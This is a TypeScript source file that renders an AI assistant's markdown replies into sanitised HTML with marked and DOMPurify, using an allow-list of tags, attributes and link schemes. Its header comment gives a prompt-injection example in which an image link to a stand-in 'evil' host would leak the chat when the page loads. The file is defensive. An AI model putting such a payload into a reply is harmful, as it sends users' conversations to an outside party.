/**
 * Source of `/_dg/format.js` — chat formatting for demo pages (L5).
 *
 * Bundled by `pnpm demos:format` (esbuild, minified IIFE) into
 * ./chat-format.generated.ts, which the gateway serves from the demo's own
 * host: same origin as the page, so no CDN and no trust-list entry. Never
 * imported by the app.
 *
 * The standard pair (repo rule: a maintained library over a bespoke one):
 * `marked` turns the assistant's markdown into HTML, `DOMPurify` keeps only
 * the tags a chat reply needs. Deliberately NOT allowed:
 *   - images: a prompt-injected reply could carry `![](https://evil/?q=<chat>)`
 *     and the browser would send the conversation away without a click;
 *   - raw HTML beyond the list, scripts, styles, forms, frames, event handlers;
 *   - links other than http(s)/mailto. Links open in a new tab, noopener.
 *
 * The page calls `window.dgFormat(markdown)` → safe HTML (the SDK's
 * `dg.chat(…, { into })` and `dg.format()` load this file and do it for you).
 */

import { marked } from "marked";
import DOMPurify from "dompurify";

export const ALLOWED_TAGS = [
  "p", "br", "strong", "b", "em", "i", "del", "s", "code", "pre", "blockquote",
  "ul", "ol", "li", "a", "h1", "h2", "h3", "h4", "h5", "h6", "hr",
  "table", "thead", "tbody", "tr", "th", "td",
];
export const ALLOWED_ATTR = ["href", "title", "start", "align"];
const SAFE_LINK = /^(?:https?:|mailto:)/i;

DOMPurify.addHook("afterSanitizeAttributes", (node) => {
  if (node.tagName === "A") {
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow");
  }
});

function dgFormat(markdown: string): string {
  const html = marked.parse(String(markdown ?? ""), { gfm: true, breaks: true, async: false }) as string;
  return DOMPurify.sanitize(html, { ALLOWED_TAGS, ALLOWED_ATTR, ALLOWED_URI_REGEXP: SAFE_LINK, ADD_ATTR: ["target", "rel"] });
}

(window as unknown as { dgFormat: typeof dgFormat }).dgFormat = dgFormat;
